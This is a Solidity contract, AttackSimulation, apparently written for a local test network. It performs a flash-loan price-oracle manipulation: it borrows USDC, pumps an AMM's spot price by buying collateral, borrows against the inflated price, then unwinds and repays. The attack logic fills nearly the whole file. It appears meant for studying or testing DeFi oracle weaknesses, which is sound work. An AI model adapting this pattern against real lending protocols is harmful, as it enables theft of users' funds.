pragma solidity ^0.8.24;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import "@openzeppelin/contracts/access/Ownable.sol";
import "@openzeppelin/contracts/utils/ReentrancyGuard.sol";

import "./MockFlashLoan.sol";
import "./SimpleAMM.sol";
import "./LendingProtocol.sol";


contract AttackSimulation is
    IFlashLoanReceiver,
    Ownable,
    ReentrancyGuard
{
    using SafeERC20 for IERC20;

    MockFlashLoan public immutable flashLender;
    SimpleAMM public immutable amm;
    LendingProtocol public immutable lending;

    IERC20 public immutable collateral;
    IERC20 public immutable usdc;

    bool private attackActive;

    event AttackExecuted(
        uint256 flashAmount,
        uint256 flashFee,
        uint256 borrowedAmount,
        uint256 originalPrice,
        uint256 manipulatedPrice
    );

    constructor(
        address flashLender_,
        address amm_,
        address lending_
    ) Ownable(msg.sender) {
        require(block.chainid == 31337, "Local network only");


        require(
            flashLender_.code.length > 0 &&
            amm_.code.length > 0 &&
            lending_.code.length > 0,
            "Invalid contract"

        );

        flashLender = MockFlashLoan(flashLender_);
        amm = SimpleAMM(amm_);
        lending = LendingProtocol(lending_);

        collateral = amm.collateralToken();
        usdc = amm.usdcToken();

        require(
            address(flashLender.token()) == address(usdc),
            "Flash loan token mismatch"
        );

        require(
            address(lending.collateralToken()) == address(collateral) &&
            address(lending.usdcToken()) == address(usdc),
            "Lending token mismatch"
        );
    }

    // Deposit the collateral before the flash attack.
    function depositCollateral(
        uint256 amount
    ) external onlyOwner nonReentrant {
        require(amount > 0, "Invalid amount");

        collateral.safeTransferFrom(
            msg.sender,
            address(this),
            amount
        );

        collateral.forceApprove(address(lending), amount);
        lending.depositCollateral(amount);
    }

    // Starting the atomic flash loan simulation

    function executeAttack(
        uint256 flashAmount,
        uint256 borrowAmount
    ) external onlyOwner nonReentrant {
        require(!attackActive, "Attack already active");
        require(flashAmount > 0, "Invalid flash amount");
        require(borrowAmount > 0, "Invalid borrow amount");

        attackActive = true;

        flashLender.flashLoan(
            flashAmount,
            abi.encode(borrowAmount)
        );

        attackActive = false;
    }

    // Execution by the flash loan provider

    function onFlashLoan(
        uint256 amount,
        uint256 fee,
        bytes calldata data
    ) external override {
        require(
            msg.sender == address(flashLender),
            "Unauthorized callback"
        );


        require(attackActive, "No active attack");

        uint256 borrowAmount = abi.decode(data, (uint256));

        uint256 originalPrice = amm.getSpotPrice();

        // Step 1: Buy the collateral using flash loaned usdc
        usdc.forceApprove(address(amm), amount);

        uint256 collateralReceived = amm.swap(
            address(usdc),
            amount,
            0
        );

        // Step 2: Record the inflated AMM spot price

        uint256 manipulatedPrice = amm.getSpotPrice();

        // Step 3: Attempt borrowing at oracle price
        lending.borrow(borrowAmount);

        // Step 4: Reverse the manipulation
        collateral.forceApprove(
            address(amm),
            collateralReceived
        );


        amm.swap(
            address(collateral),
            collateralReceived,
            0
        );

        // Step 5: Repay flash loan principal + fee

        uint256 repayment = amount + fee;

        require(
            usdc.balanceOf(address(this)) >= repayment,
            "Insufficient flash repayment"
        );

        usdc.forceApprove(
            address(flashLender),
            repayment
        );

        emit AttackExecuted(
            amount,
            fee,
            borrowAmount,
            originalPrice,
            manipulatedPrice
        );
    }

    // retrieval of reminaing usdc
    function withdrawUSDC(
        uint256 amount
    ) external onlyOwner nonReentrant {
        require(!attackActive, "Attack active");
        usdc.safeTransfer(msg.sender, amount);
    }

    // repaying any outstanding debt

    function repayDebt(
        uint256 amount
    ) external onlyOwner nonReentrant {
        require(!attackActive, "Attack active");
        require(amount > 0, "Invalid amount");

        usdc.safeTransferFrom(
            msg.sender,
            address(this),
            amount
        );

        usdc.forceApprove(address(lending), amount);
        lending.repay(amount);
    }

    // Recover the collateral
    function withdrawCollateral(
        uint256 amount
    ) external onlyOwner nonReentrant {
        require(!attackActive, "Attack active");

        lending.withdrawCollateral(amount);
        collateral.safeTransfer(msg.sender, amount);

    }


}
